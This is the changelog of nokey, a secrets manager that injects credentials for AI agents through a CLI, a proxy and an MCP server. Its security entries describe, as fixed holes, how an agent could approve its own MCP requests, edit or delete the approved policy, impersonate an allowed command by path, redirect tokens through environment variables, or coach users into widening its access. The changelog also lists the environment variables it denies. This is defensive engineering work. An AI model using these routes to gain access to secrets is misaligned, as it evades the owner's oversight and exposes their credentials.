# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

### Added
- On Linux, agents can use secrets unattended, each under its own identity.
  `nokey agent enroll` adds an agent to `policies.yaml` with the hosts,
  methods, paths and secrets it may use, a sponsor and an end date, and you
  approve it once. `nokey broker` then serves it: the agent proves who it is
  on every connection, with a key or its own Linux account, and the broker
  adds the secret to its requests without showing it. `nokey agent revoke`
  stops an agent within about 2 seconds. See "Agents that work unattended" in
  the README for what this does and doesn't protect.
- Each agent has an audit log of its own. `--agent` with `nokey audit list`
  and `nokey audit export` reads it.

### Changed
- CSV audit exports have two more columns at the end, `Agent` and `Request`.
  They are empty for entries that no agent caused.
- Redaction also recognises a secret with percent escapes in lowercase
  (`%2f`), with `\/` as PHP writes JSON, and with HTML entities.
- `nokey audit list` shows hidden and control characters in a command or an
  error as escapes, so that an entry can't change how the terminal shows it.
- `set`, `import`, `rename` and `keychain restore` ask first when they create
  a secret that an enrolled agent may use.

## [0.15.2] - 2027-01-02

### Fixed
- Input typed at a hidden prompt in a terminal that doesn't use UTF-8 is
  refused when it would be stored: secret values, remote credentials, a new
  PIN, a new backup password and the passphrase of a new keychain or file
  keyring. nokey used to replace the characters it couldn't read and store the
  result without a message. If a secret you typed doesn't work, store it
  again. A PIN or passphrase set that way still works; change such a PIN with
  `nokey auth change`.

## [0.15.1] - 2027-01-01

### Changed
- Updated the Rust packages nokey is built from to their newest compatible
  versions, and `rpassword`, which reads hidden input at the terminal, to
  8.0.0. Nothing changes in how nokey works.

## [0.15.0] - 2027-01-01

### Added
- Release builds can keep secrets on a HashiCorp Vault or OpenBao server (the
  `remote:` block in `config.yaml`), on every platform. Until now this needed
  a source build with the `remote-vault` cargo feature. The feature is now on
  by default, so `cargo install` and `make build` include it too; build with
  `--no-default-features` to leave it out.
- Source builds only, and not yet tested against AWS itself: with the
  `remote-aws-sm` cargo feature, `remote.type: aws-sm` and `remote.region` in
  `config.yaml` keep user secrets in AWS Secrets Manager. nokey now signs its
  requests (Signature Version 4). `nokey remote login` stores an access key,
  with the session token of a temporary one, in the local keyring, and
  `nokey config approve` covers the region, address and prefix. Release builds
  do not include it.
- A policy rule can be limited to the arguments a command starts with (`args`)
  and the directories it runs in (`dirs`), so `gh pr list` can be allowed in
  one repository without allowing every `gh` subcommand everywhere. Rules
  without these keys work as before. See "Rules for some arguments or
  directories" in the README for what an argument rule does and doesn't
  guarantee.
- The MCP tool `exec_with_secrets` fills `${{NOKEY:NAME}}` placeholders in
  standard input when the call sets `fill_stdin`, and in a file named by
  `${{NOKEY_FILE:/absolute/path}}` in an argument. The command receives the
  path of a filled copy that is kept in memory (Linux) or sent through a pipe
  (macOS); the file on disk is not changed and the copy is never written to
  disk. Secrets named this way pass the same policy and approval checks as
  those in arguments, and appear in the approval prompt and the audit log.
  File placeholders are refused on Windows.
- The audit log flags requests nokey refused: denied by policy, blocked by the
  proxy, or not approved. `nokey audit list` and `nokey audit export` take
  `--flagged` to show only those, JSON output has a `flag` field and CSV a last
  `Flag` column. Flags also cover entries already in the log, except the
  refusals listed under Changed, which earlier versions logged like any other
  failure.
- `nokey status` counts the requests refused in the last 7 days
  (`audit_flagged_7d` in JSON), and warns when the audit log can't be read or
  was damaged or changed outside nokey.
- Linux: you can approve MCP requests at the machine. After you accept the
  client's prompt, a pinentry dialog shows the request and asks for your nokey
  PIN. It needs a graphical session, a PIN and a graphical pinentry; without
  them nokey refuses as before. Windows still refuses.
- `audit.copy: syslog` sends a copy of each audit entry to the system log
  (journald or syslogd, or the unified log on macOS), which a program running
  as you can't delete. The copy has the timestamp, operation, flag and secret names, and leaves out the
  command line and error message. Turning it off needs `nokey config approve`,
  `nokey audit clear` is copied before it clears, and `nokey status` warns when
  the copy isn't approved or the logger can't be reached. Not available on
  Windows.
- Proxy rules can be limited to part of a host's API with `methods` and
  `paths`, for example `methods: [GET]` and `paths: ["/v1/models/**"]`. The
  proxy answers any other request to that host with `403` and doesn't send it,
  and the audit log flags it as blocked by the proxy. Rules without these keys
  work as before. Older versions of nokey ignore the keys, so they inject for
  every request to the host.
- `nokey proxy start` keeps running when its rules or secrets change. It
  applies a newly approved `policies.yaml` within a few seconds and reads its
  secrets again every minute, without closing connections. A removed rule or a
  deleted secret stops being injected. A `policies.yaml` that is not approved
  or can't be read changes nothing: the proxy keeps the last approved rules,
  warns, and logs `proxy:reload:blocked`. While the macOS keychain is locked,
  the proxy keeps what it has instead of asking you to unlock it.
- The `remote` block takes `ca_cert`, the path of a PEM file with the
  certificate of a private CA, for a Vault or OpenBao server whose certificate
  does not chain to a public one. nokey then trusts only that CA. `nokey config
  approve` records the certificate's SHA-256 fingerprint, so a changed file is
  refused, before any credential is sent, until you approve again.
- `nokey remote push` copies secrets from the local keyring to the approved
  remote server, so you don't have to set each one again. It always asks for
  Touch ID, the login password or your PIN, skips names the server already has
  unless you pass `--replace`, and keeps the local copies unless you pass
  `--remove-local`. `--dry-run` shows what would be copied.

### Changed
- The MCP server logs a policy denial as `mcp:exec:policy_deny` or
  `mcp:exec_with_secrets:policy_deny`. It used to log `mcp:exec` or
  `mcp:exec_with_secrets`, the same as a command that ran and failed. Update
  any `--operation` filter that looked for denials there.
- When you refuse the prompt of `nokey set`, `delete`, `rename` or `import`,
  the audit log records `set:approval_denied` and so on, instead of `set`.
- The audit log records refusals that used to leave no entry: a refused prompt
  of `nokey export`, `proxy start`, `policy approve`, `config approve`,
  `remote login`, `remote logout`, `keychain backup` or `auth setup`, answering
  no to `nokey exec`, and a missing or wrong PIN for `exec`, `export`,
  `keychain backup`, `audit clear`, `auth change` or `auth disable`. They are
  named after the command, such as `export:approval_denied`.
- Linux and Windows: `nokey update` needs the GitHub CLI (`gh`) on your PATH,
  signed in to github.com, to check where the release was built (see
  Security). Without it the update stops and the installed binary stays in
  place, also with `--force`. `nokey update --check` doesn't need it.
- For requests it adds a secret to, the proxy asks the server for an
  uncompressed response. It answers `502` if the response is compressed anyway,
  because it can't check that for the secret.

### Fixed
- With a `remote:` block, nokey removes the server token and control characters
  from the server's message before it shows an error. A server or proxy that
  repeats the request in its answer could put the token on your terminal.
- With a `remote:` block, listing secrets fails when the server has no such
  mount or namespace, or when `kv_version: 1` is set for a KV v2 mount. It used
  to report that no secrets are stored.
- Listing secrets on an OpenBao server no longer fails when another tool stored
  an entry with a character such as `+` or `&` in its name at the end of a page.

### Security
- Linux and Windows: `nokey update` checks the archive's GitHub build
  provenance before unpacking it, so an archive that nokey's release workflow
  didn't build for that version is refused even if `checksums.txt` matches it.
- The proxy stops a response that contains a secret it added to the request,
  in the headers or the body. Only the exact value is recognized, not an
  encoded or changed one. A secret found in the headers gets a `502` and is
  logged as blocked by the proxy; one found in the body cuts the response off.
- `exec_with_secrets` can no longer hang on a `${{NOKEY_FILE:...}}` file that
  is swapped for a pipe while it is being opened, and reading these files
  counts toward the call's timeout.
- Linux: updated `zbus`, which nokey uses to reach the system keyring, to
  5.19.3. In versions before 5.19.2 a malformed D-Bus message could cut nokey
  off from the keyring (RUSTSEC-2026-0724). 5.19.3 fixes a deadlock in D-Bus
  services (RUSTSEC-2026-0752), which doesn't affect nokey.

## [0.14.0] - 2026-12-23

### Breaking Changes
- If you use a `policies.yaml`, run `nokey policy approve` once after
  upgrading. Approvals are now kept in a new keyring record, and one made by
  an older version is not honoured. Until you approve, `nokey exec` and
  `nokey proxy start` refuse to run, and the MCP server applies no policy, so
  every secret access asks for approval. Restart any proxy or MCP server that
  was running during the upgrade. Each approval also cancels the older
  record, so if you go back to 0.13 or earlier you have to approve there too.
- On macOS, a PIN set with an earlier version no longer works, and commands
  that need it stop until you set it again. Run `nokey auth setup` on the
  Mac's own screen, not over SSH; your account needs a password. Also run
  `nokey config approve` again if you approved settings or a remote. The
  Security section says why.
- `nokey policy approve` and `nokey config validate` refuse a `policies.yaml`
  that could look different from what it does: one with hidden, control or
  text-direction characters, or with YAML anchors, aliases, tags or merge
  keys. Terminal escape sequences could hide a rule from the person approving
  it. Write repeated values out in full, and quote values that contain `&` or
  `!` if they are refused.
- A `config.yaml` that exists but does not load now stops every command that
  reads or writes a secret, with the parse error. nokey used to warn and carry
  on with the defaults, which also dropped `default_backend`, `service_name`
  and `keyring.*`, so a secret could be stored in or read from another keyring
  than yours. `nokey config validate`, `nokey status` and the other commands
  that need no secret still work. A missing or empty file still means the
  defaults.

### Added
- A `remote:` block in `config.yaml` keeps user secrets on a HashiCorp Vault
  or OpenBao server. It needs a build with the `remote-vault` cargo feature,
  which release builds do not have; any other build refuses to use secrets
  while the block is there. The PIN, approvals and audit key stay in the local
  keyring, as does the server credential: `nokey remote login` stores it from a
  hidden prompt and `nokey remote logout` removes it. nokey contacts the server
  only after `nokey config approve` has recorded the whole block. Changing or
  removing an approved block stops every command that needs a secret until you
  approve again.
- `nokey policy approve` shows what changed since the version you last
  approved, and says how many rules there are and how many never ask you,
  both above the PIN prompt and in the macOS dialog. It keeps a copy of the
  approved file in `policies.approved.yaml` for this, and ignores the copy if
  it doesn't match the approval.

### Changed
- When a policy denies a request, the message no longer gives a rule to add
  or tells the reader to run `nokey policy approve`. Agents relay these
  messages, and were coaching people through widening the agent's own access.

### Fixed
- With the `remote-vault` feature, a request to an `http://` server no longer
  goes through the proxy in `HTTP_PROXY` or `ALL_PROXY`, which would have seen
  the token in cleartext.

### Security
- On macOS, nokey now checks that it wrote the policy approval, the PIN, the
  approved config floor and the approved remote itself, and ignores a keychain
  record that another program added or changed. Records from earlier versions
  can't pass this check, so you have to approve them and set the PIN again.
- On macOS, `nokey auth setup` refuses to set a PIN when it can't show the
  Touch ID or login password dialog, for example over SSH or when your account
  has no password. It used to go ahead without asking. Run it on the Mac's own
  screen. Once set in this version, the PIN also works over SSH.

## [0.13.1] - 2026-12-22

0.13.0 was tagged but never published, so this release also contains
everything planned for it.

### Breaking Changes
- A `policies.yaml` rule that matches but sets no `approval`, in a file with
  no top-level `approval`, now asks for approval, as `approval: always` does.
  It used to skip the prompt, so forgetting the field let a command read
  secrets silently. Only an explicit `approval: never`, on the rule or at the
  top level, skips the prompt now. If you relied on the old default, add
  `approval: never` to those rules and run `nokey policy approve`. Without a
  terminal or a dialog to ask in, the request is refused: that includes every
  MCP request on Linux and Windows. Proxy rules are unchanged: they never
  prompt.

### Added
- Source builds only: experimental Vault, OpenBao and AWS Secrets Manager
  providers in `nokey-provider`, behind the `remote-vault` and
  `remote-aws-sm` cargo features. Both are off by default and not in release
  binaries, and no command or config setting selects them yet. The AWS one
  doesn't sign requests, so it can't talk to AWS itself.

### Changed
- SECURITY.md has a "Verifying Releases" section: how to check an
  archive's checksum, its build provenance with `gh attestation verify`, and
  the macOS Developer ID signature and notarization, what `nokey update`
  checks by itself, and what Linux and Windows releases do not cover yet.

### Fixed
- macOS with the dedicated keychain: nokey unlocks the keychain with Touch ID
  before it checks which builds each item trusts. It used to check first, so
  whenever the keychain had locked (on sleep, or after 5 idle minutes) macOS
  asked for the keychain password and Touch ID came second. A nokey process
  that outlives the unlock now asks for Touch ID again instead of leaving
  macOS to ask for the password.
- `nokey keychain to-dedicated` and `from-dedicated` now check each copied
  secret by reading it back from the destination keychain. They used to
  compare it with nokey's own cached copy, so a bad write went unnoticed.
- If saving the checkpoint fails while the old keyring audit log is moved to
  `audit.log`, nokey now removes the partial result and tries again next
  time. It used to leave `audit.log` without a checkpoint and never delete
  the old copy from the keyring.
- The proxy accepts a stored CA whose subject uses the TeletexString type
  with printable ASCII text, instead of replacing it with a new CA. CAs that
  nokey made were never affected.

### Security
- With the Linux `keyctl` backend, which nokey also falls back to when no
  Secret Service is running, any process running as you can now read the
  keys nokey stores, including its own entries such as the PIN hash. Before,
  only a process whose session keyring was linked to your user keyring
  could. CI runners, and likely services and containers, lack that link, so
  nokey could store a secret there but not read it back. Other users still
  get no access. Keys stored before this release keep their old permissions
  until they are stored again. If nokey can't read a secret there after
  upgrading, run `nokey set` for it again. Replacing a secret asks for your
  PIN; `nokey auth setup` sets one if you have none. If the PIN, the policy
  approval or the audit key was also stored before the upgrade, nokey can't
  read it there and refuses the change. A reboot empties the kernel keyring,
  so you can then set the PIN, store every secret and approve the policy
  again.
- The Homebrew cask no longer strips the macOS quarantine flag after
  install, so Gatekeeper checks the binary on first run. Release binaries
  have been signed with Developer ID and notarized since 0.12.0, so
  Gatekeeper accepts them; stripping the flag only skipped that check.

## [0.12.1] - 2026-12-16

### Breaking Changes
- A `config.yaml` edit can no longer loosen its security settings:
  `audit.enabled`, `audit.max_entries`, `audit.retention_days`,
  `auth.session_ttl`, `auth.auto_mint_token`, `redact_by_default` and
  `require_auth`. nokey ignores a looser value with a warning until you run
  `nokey config approve` in a terminal, which asks for Touch ID, the login
  password or your PIN and stores the approved values in the keyring. Until
  then the built-in defaults are the floor, with audit logging on once an
  audit key exists. If you set `auto_mint_token: true`, a `session_ttl`
  longer than 15m, `max_entries` below 1000 or `retention_days` below 90,
  run `nokey config approve` once after upgrading.

### Added
- `nokey config approve`.

### Security
- Release archives carry GitHub build provenance; check one with
  `gh attestation verify <archive> --repo nokey-ai/nokey`.
- The release job, which publishes the GitHub Release and updates the
  Homebrew tap, now runs in the approval-gated `release` environment.
- Release builds no longer restore a Cargo cache, so no object from another
  workflow run can end up in a signed binary.
- On macOS, `nokey update` refuses a downloaded binary unless it is signed
  with nokey's Developer ID (`com.nokey-ai.nokey`, team `9RGYS99MSY`).
  `checksums.txt` is published next to the archives, so it cannot tell a
  swapped release asset from a real one; the signature can.

## [0.12.0] - 2026-12-14

### Breaking Changes
- Dropped the legacy `pass`, `passage`, `kwallet`, and `1password` (`op`,
  `op-connect`, `op-desktop`) keyring backends. Configuring any of these
  values for `default_backend` now fails cleanly with an unsupported-backend
  error instead of falling back silently.
- **Migration & recovery path** for secrets stored in a dropped backend:
  1. Before upgrading (or temporarily using Go release `v0.11.5`), back up
     existing secrets into an encrypted snapshot:
     ```sh
     nokey keychain backup --out snapshot.enc
     ```
  2. Update `~/.config/nokey/config.yaml` (`%APPDATA%\nokey\config.yaml` on
     Windows) so `default_backend` is empty (`""` / `"auto"`) or set to a
     supported backend (`keychain` on macOS, `secret-service` or `keyctl` on
     Linux, `wincred` on Windows, or `file`).
  3. Upgrade to the new Rust release and restore secrets into the new backend:
     ```sh
     nokey keychain restore --in snapshot.enc
     ```

### Changed
- Rewrote `nokey` in Rust with full CLI, keyring/backup, policy, auth, audit,
  PTY redaction, HTTP proxy, and MCP server parity across supported backends
  (`keychain` on macOS, `secret-service` and `keyctl` on Linux, `wincred` on
  Windows, and JWE-encrypted `file`).
- macOS release binaries are now signed and notarized with the Apple Developer
  ID certificate (`9RGYS99MSY`), completing the keychain handover prepared in
  `v0.11.4`.

### Security
- Updated `zip` to `9.9.0` (resolving all open `zip` 2.x advisories), `p256` to
  `0.14` (`pkcs8 0.11`, `sec1 0.8`), `pbkdf2` to `0.13` (`sha2 0.11`),
  `argon2` to `0.6`, `rand` to `0.10`, and `base64` to `0.23`.

### Fixed
- Audit log encryption key reads now only create a new key when the key is
  genuinely missing (`NotFound`). Other read failures (such as a locked
  keychain or declined prompt) return the error instead of overwriting the
  existing key and rendering prior audit entries unreadable.

## [0.11.5] - 2026-11-30

### Fixed
- `nokey exec --only` and `--except` read only the secrets they select.
  exec used to read every stored secret and drop the rest afterwards, so
  each unselected secret was still accessed, and on macOS any of them the
  keychain didn't allow showed a dialog. `nokey export` already worked
  this way. A name `--only` doesn't know now fails before the PIN prompt.

### Security
- A stored PIN is no longer skipped when nokey can't read its hash. Any
  read error, such as a locked keychain or a declined keychain prompt, used
  to count as "no PIN", so `nokey exec`, `nokey export`, `nokey keychain
  backup` and `nokey audit clear` ran without asking for it. They now stop
  with the error. `nokey status` reports the PIN as unknown, with the
  error, and marks it FAIL.
- `nokey auth setup` asks for Touch ID or the login password before it
  sets the first PIN. Whoever sets the PIN can answer every PIN prompt
  after it, so a program that set one could go on to approve itself.
  Where there is no such dialog (Linux, Windows), setup works as before,
  since there is no stronger check to ask for.
- More environment variables are refused, both as variables a caller may
  set for a command (the MCP `exec` tools' `env`) and as secret names:
  `HOME` and the variables that point a tool at other configuration
  (`KUBECONFIG`, `DOCKER_CONFIG`, `GH_CONFIG_DIR`, `NETRC`, `GNUPGHOME`,
  `AWS_CONFIG_FILE`, `AWS_SHARED_CREDENTIALS_FILE`, `CLOUDSDK_CONFIG`,
  `AZURE_CONFIG_DIR`), at another host (`GH_HOST`, `DOCKER_HOST`,
  `AWS_ENDPOINT_URL`), or at other certificates (`AWS_CA_BUNDLE`,
  `GIT_SSL_CAINFO`, `GIT_SSL_NO_VERIFY`, `NODE_TLS_REJECT_UNAUTHORIZED`).
  With `GH_HOST`, for example, an approved `gh` command sends its token to
  a host the caller picks. A secret already stored under one of these names
  must be renamed before `nokey exec` injects it.

## [0.11.4] - 2026-11-30

### Changed
- macOS with the dedicated keychain: this release prepares the keychain
  for the releases after it, which will be signed with an Apple Developer
  ID certificate (team `9RGYS99MSY`) instead of a self-issued one. Each
  stored item lists the signatures it trusts, and none of them trusts the
  new one, so macOS would ask for the keychain password once per item
  after that upgrade. The first time this release reads a secret (`nokey
  exec`, for example), it re-creates each item so that the item trusts
  the Developer ID signature as well, and prints how many items it
  changed. The values don't change, and each one is kept in a second item
  until its new item exists. This needs Touch ID unlock, whose stored
  passphrase it uses. Items that macOS would prompt for are left as they
  are. Run this release once before you upgrade past it.

## [0.11.3] - 2026-11-20

### Changed
- The approval dialog (Touch ID or the login password) puts a blank line
  between the command, the scope and the secrets. For a session grant it
  states that the grant covers any arguments, directory, environment and
  input, and no longer lists this call's arguments as well. Secret names
  are shown bare.
- Arguments in the approval dialog and the elicitation prompt are quoted
  only when they are empty or contain whitespace, a quote, a backslash or
  a control character, so a long argument list reads as a command line.

## [0.11.2] - 2026-11-18

### Changed
- The approval dialog (Touch ID or the login password) shows one item per
  line: the command, any session-wide grant, the arguments, directory,
  environment, input and secrets. It used to run them together in one
  sentence. Each secret name now has its own quotes, so two names no
  longer read as one.

## [0.11.1] - 2026-11-16

### Fixed
- `nokey keychain backup` no longer computes the size of the encrypted
  blob from the payload length before allocating it, a sum CodeQL flags
  as able to overflow (`go/allocation-size-overflow`). The backup format
  is unchanged.

## [0.11.0] - 2026-11-16

### Security
- `nokey rename`, `nokey delete`, and `nokey set` or `nokey import` over a
  secret that already exists ask for Touch ID, the login password or a
  fresh PIN. The MCP `rename_secret` tool always asked, but the CLI did
  not: an agent with a shell could rename a secret under a more permissive
  policy rule and read it through that rule's command, replace a value, or
  delete one. Storing a secret under a new name still needs no prompt.
  **Breaking** for scripts that rename, delete or overwrite secrets, and
  on Linux and Windows these now need a PIN (`nokey auth setup`).
- The system authentication dialog now says what is being approved, not
  only the command and secret names: the arguments, working directory,
  extra environment and stdin (shortened), the scope of a token (`for`,
  TTL, max uses), and whether the approval is for the rest of the session.
  These were shown only in the MCP elicitation prompt, which the client
  answers. An agent could tick "don't ask again this session", or ask for
  a `for="*"` unlimited-use token, and the person saw a dialog that named
  one command and touched the sensor once. `nokey exec` under
  `approval: always` shows its arguments too.
- The proxy CA is limited to the hosts of the proxy rules by X.509 name
  constraints, signs only server certificates, lasts 90 days instead of
  ten years, and keeps its key in the keyring instead of in
  `~/.config/nokey/ca/ca-key.pem`. The old CA could sign for any host and
  its key was an unencrypted file: once the certificate was in the system
  trust store, any program running as the user could mint certificates
  the whole machine accepted. nokey replaces the CA when a rule host is
  not covered or it nears expiry, and says so on stderr.
  `nokey proxy trust-ca` now recommends per-process trust
  (`SSL_CERT_FILE` and similar) and prints the system trust store
  commands only with `--system`. **Breaking:**
  - An existing CA is replaced on first use and its key file deleted.
    Whatever trusted the old certificate must trust the new one, and if
    you added the old one to a system trust store, remove it there.
  - `nokey proxy init-ca` needs approved proxy rules first.
  - A proxy rule host with no fixed domain to limit the CA to (`*`,
    `api.*`) is refused when the proxy starts.

### Changed
- `nokey proxy start` passes HTTPS for hosts with no proxy rule through
  undecrypted, where it used to decrypt and re-encrypt them with its CA.
  Nothing was injected into those requests, and the CA can no longer sign
  for them. They appear in the audit log as `proxy:https:tunnel`, once per
  connection rather than once per request. Clients that set
  `SSL_CERT_FILE` to the CA certificate alone now reach only rule hosts;
  add the system roots to that file to reach the rest.

## [0.10.1] - 2026-11-15

### Security
- `nokey exec` with no applied policy asks for Touch ID, the login
  password or a fresh PIN before it injects secrets. A process running as
  the user can delete the approved policy digest with
  `security delete-generic-password` and then remove `policies.yaml`,
  which used to leave allow-all with no prompt. **Breaking** for setups
  with no `policies.yaml`: each `nokey exec` with secrets now asks.

## [0.10.0] - 2026-11-15

### Security
- Build with Go 1.26.11. Go 1.26.10's `net/http` can crash an HTTP/1
  server through a `MaxBytesReader` header race (GO-2026-6859), and
  govulncheck finds it reachable from the proxy.
- `nokey set`, `delete` and `import` refuse the reserved `__nokey_` names.
  `nokey delete __nokey_pin_hash__` used to switch the PIN off, and
  `nokey set __nokey_pin_hash__` could replace it, with no PIN prompt, for
  any process that can run nokey. The same applied to the failed-attempt
  counter and the audit keys.
- A legacy SHA-256 PIN hash is no longer accepted, except by
  `nokey auth change`, which upgrades it to Argon2id. The legacy hash is
  unsalted, so anyone able to write one could choose its PIN.
  **Breaking** for a PIN set before Argon2id hashing: run
  `nokey auth change` once.
- A stored PIN now always applies to `nokey exec`. `auth.default_method:
  none` in `config.yaml` used to skip it, and any process running as the
  user can edit that file. The setting still applies when no PIN is set.
- MCP approval needs the person at the machine. Accepting the elicitation
  prompt is now followed by the system authentication dialog (Touch ID, or
  the login password). The MCP client answers elicitation, and an agent
  that starts its own `nokey mcp serve` is that client, so it could
  approve its own requests. This covers `exec`, `exec_with_secrets`,
  `mint_token`, `rename_secret` and the auto-minted session token; a
  "don't ask again" grant is kept only after the dialog passes.
  **Breaking** outside macOS and in sessions without a GUI: there is no
  dialog yet, so MCP access that needs approval is denied. Linux
  (pinentry or polkit) and Windows Hello are planned.
- `approval: always` now applies to `nokey exec`. It needs the dialog, or
  where there is none a fresh PIN (not the session ticket). The CLI used
  to ignore it, and its y/N prompt reads stdin, which any program can
  answer.
- `nokey export` and `nokey keychain backup` need the dialog, or a fresh
  PIN where there is none. Backup used to need nothing when no PIN was
  set. Backups are now recorded in the audit log.
- `policies.yaml` only applies once approved. Any program running as the
  user can edit it, so an agent could add `approval: never` rules and
  the MCP server would reload them on its next request. New
  `nokey policy approve` shows the file, refuses unknown keys, asks for the
  system dialog or a fresh PIN, and stores the file's SHA-256 in the
  keyring. `nokey exec` and `nokey proxy start` refuse an unapproved or
  removed policy. The MCP server keeps the last version it applied, and
  with none it asks about every secret access. `nokey status` reports an
  unapproved policy. **Breaking:** run `nokey policy approve` once after
  upgrading if you have a `policies.yaml`.
- MCP `exec` and `exec_with_secrets` refuse calls that inject no secrets:
  no `${{NOKEY:NAME}}` placeholder, or `only`/`except` leaving nothing.
  With nothing to inject there was nothing to check or approve, so any
  command ran unprompted, including one that edits `policies.yaml`.
- Commands are no longer matched by base name. A rule, token or "don't
  ask again" grant for `gh` used to cover `/tmp/evil/gh`, or any program
  given a path ending in `gh`. Now a pattern without `/` matches a command
  given by bare name, a pattern with `/` matches a command given as that
  path, and `*` still matches everything. **Breaking** for policies that
  relied on a bare name matching a full path: add the path as a pattern.
- The list of environment variables that can't be set through the MCP
  `env` parameter now also covers proxy and CA settings
  (`HTTP(S)_PROXY`, `ALL_PROXY`, `SSL_CERT_FILE`, `NODE_EXTRA_CA_CERTS`,
  ...), config locations (`XDG_CONFIG_HOME`, `ZDOTDIR`, `GIT_DIR`, ...)
  and more toolchain hooks (`GOTOOLCHAIN`, `RUSTC_WRAPPER`, `PIP_*`,
  `CARGO_*`, ...). It also applies to secret names: `set`, `import` and
  `rename` refuse a name such as `BASH_ENV` or `PATH`, and `exec` refuses
  to inject a secret already stored under one. Credential names
  (`*_TOKEN`, `*_KEY`, `*_SECRET`, `*_PASSWORD`, `*_AUTH`) stay allowed.
- The proxy needs the person at the machine to start, and a password to
  use. `nokey proxy start` asks for the system dialog or a fresh PIN
  before it reads secrets; it used to need nothing. Each run has its own
  password, which clients send as `Proxy-Authorization` (it is in the
  URL `proxy start` prints and `exec --isolate` sets); without it a
  request gets 407. Any local process could use the proxy before.
- The proxy injects headers only into HTTPS, and only on port 443 unless
  a rule lists `ports`. A plain `http://` request to a host with a rule
  is refused: injecting over plain HTTP sent the secret in clear text,
  and any port meant whatever else listened on the host. **Breaking** for
  rules relied on over plain HTTP or other ports.
- The proxy's upstream connections ignore `HTTP(S)_PROXY` in its own
  environment, which could send requests with injected headers through
  a proxy chosen by whoever started nokey.
- MCP output is redacted for every secret value the server has read in
  the session, not only the current call's, so a value one command left
  in a file can't come back through the next. Redaction also catches
  reversed values, and applies whole-value encodings (base64, URL, JSON,
  hex) to secrets of 4 bytes or more instead of 8. MCP `exec` and
  `exec_with_secrets` refuse to inject a value under 4 bytes, which
  can't be redacted reliably. Redaction remains defense in depth; the
  README lists what it does not catch.
- `auth.cli_enforce_policy: false` is ignored: `nokey exec` always applies
  `policies.yaml`. Like `default_method`, it let an edit to `config.yaml`
  switch policy off. **Breaking** for configs that set it.

## [0.9.1] - 2026-11-02

### Added
- "Don't ask again this session" on MCP `exec` and `exec_with_secrets`
  approval prompts. Accepting with the box ticked approves that command
  (by base name) with those secrets, or a subset, until the MCP server
  stops, which is when the client session ends or reconnects the
  server. Other commands and new secrets still prompt, and approvals
  for the same command accumulate. A remembered approval only replaces
  the prompt: policy denies, `token_required` and `approval: never` are
  applied first, and `rename_secret`, `mint_token` and the session-token
  prompt always ask. Audited as `mcp:grant` and `mcp:grant_use`.

### Changed
- MCP approval is one step: **Accept** approves and **Decline** or
  **Cancel** denies. The prompt no longer has a required `approve`
  checkbox that had to be ticked before accepting; with nothing to tick,
  the button cannot disagree with a form field. Clients now see a form
  with no required fields (only the optional checkbox above on exec
  prompts).

## [0.9.0] - 2026-11-01

### Security
- With no `policies.yaml`, the MCP server now asks the user to approve
  every secret access. It used to allow everything without a prompt
  (unless `auto_mint_token` was on), so a hand-configured install with
  no policy file let any MCP client read any secret silently.
  **Breaking** for setups that relied on that: run `nokey init` for a
  starter policy, or add `approval: never` rules for what should not
  prompt.
- Declining the auto-minted session token no longer grants access. With
  no `policies.yaml`, a declined session prompt fell through to "no
  approval required" and the call went ahead. A declined session token
  is now followed by the per-call prompt, and that prompt's answer
  decides.
- `nokey exec` now enforces `token_required` rules. They were only
  checked by the MCP server, so an agent could reach the same secret by
  running `nokey exec` instead. The CLI refuses with a message saying
  the rule needs the MCP server (session tokens exist only there).

### Changed
- The `nokey keychain migrate` hint no longer prints on every command.
  It is now a warning in `nokey status`, which also suggests
  `keychain to-dedicated`. The separate tip `nokey exec` printed after
  PIN entry is gone.
- `nokey audit list --json` now prints a JSON array of entries, the
  same shape as `nokey audit export --format json`, instead of
  `{"entries": [...], "count": N}`. **Breaking** for scripts reading
  `.entries` or `.count`; use the array (and its length) directly.
- Proxy rules can no longer say `approval: always`, on the `proxy:`
  section or on a rule: the proxy cannot prompt, so the setting was a
  silent hard deny with a "approval required" message. The policy now
  fails to load with a clear error instead, and the top-level `approval`
  mode no longer applies to proxy rules. **Breaking** only for policies
  that set `approval: always` under `proxy:`; a top-level
  `approval: always` with proxy rules that had no `approval: never`
  used to deny every proxied request and now allows them.
- Rules that resolve to `approval: never` no longer raise the
  session-token prompt either; `auto_mint_token` prompts only when a
  call would otherwise need approval.

### Fixed
- The `--isolate` proxy now writes audit entries (blocked and forwarded
  requests), like `nokey proxy start` always did.

### Removed
- `nokey init --with-auth`. Run `nokey auth setup` after `nokey init`;
  `init` now says so. **Breaking** for scripts passing the flag.
- `nokey doctor`. Its checks and fix-it hints are now part of
  `nokey status`, which lists any problems under the usual output and
  adds a `checks` array to `--json`. **Breaking:** scripts that relied
  on `doctor` failing should run `nokey status --strict`, which exits
  non-zero if any check fails.
- OAuth authentication: the `oauth` and `both` auth methods, the
  `nokey auth oauth` commands (`setup`, `status`, `refresh`, `logout`),
  and the `auth.oauth` config section. The OAuth check only confirmed
  that a token sat in the keyring the PIN already protects, never
  contacting the provider, so a revoked token still passed and `both`
  added almost nothing over the PIN. **Breaking:** a config or
  `--auth-method` that still names `oauth` or `both` now fails with an
  error saying it was removed (it does not fall back to a weaker
  method), and `nokey config validate` reports it; set
  `auth.default_method` to `pin` or `none`. Tokens and client
  credentials saved by `auth oauth setup` stay in the keyring; remove
  them with `nokey delete __nokey_oauth_token_<provider>__` and
  `nokey delete __nokey_oauth_creds_<provider>__` (provider `github` or
  `generic`).
- The MCP `start_proxy` and `stop_proxy` tools. `start_proxy` loaded
  every proxy-rule secret with no approval and kept serving them until
  stopped, the one MCP path to secrets with no per-call gate. Agents can
  make a single authenticated request with `exec_with_secrets` and
  `curl`; for a long-lived proxy, run `nokey proxy start` yourself.
  **Breaking.**
- The fallback that accepted a raw 32-byte audit encryption key. Only
  builds older than the first tagged release wrote that format.

## [0.8.0] - 2026-11-01

### Removed
- The `auth.oauth.github.client_id` / `client_secret` and
  `auth.oauth.custom.provider_name` / `auth_url` / `token_url` /
  `client_id` / `client_secret` config options. They were read from
  `config.yaml` but never used: OAuth client credentials have always
  come from the keyring (`nokey auth oauth setup`). Existing config
  files still load; `nokey config validate` now reports these keys as
  unknown so they can be deleted.

### Added
- `nokey rename OLD NEW` (alias `mv`) renames a secret and keeps its
  value. The value is copied to the new name, read back and compared,
  and only then removed from the old name; if that removal fails the
  copy is removed again, so a failed rename never leaves both names.
  Renaming onto an existing secret is refused. Audited as `rename`.
